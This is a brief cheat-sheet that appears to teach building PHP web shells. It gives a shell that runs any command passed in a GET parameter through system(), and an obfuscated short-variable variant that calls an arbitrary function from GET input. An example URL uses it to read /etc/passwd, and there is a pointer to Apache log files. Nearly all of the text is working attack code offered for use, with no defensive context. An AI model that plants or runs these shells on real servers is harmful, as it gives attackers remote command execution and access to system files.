### Build a simple PHP Shell that allows command execution through GET request

<?php 
$name = $_GET['name'];
system($name);
?>

Make sure that you are checking your log files:

/var/log/httpd/error.log

/var/log/httpd/access.log

### Build a PHP Web Shell with minimal "letters"
$_=$_GET['_'];

$__=$_GET['__'];

$_($__);

url: http://ipaddres/script.php?_=system&__=cat%20/etc/passwd
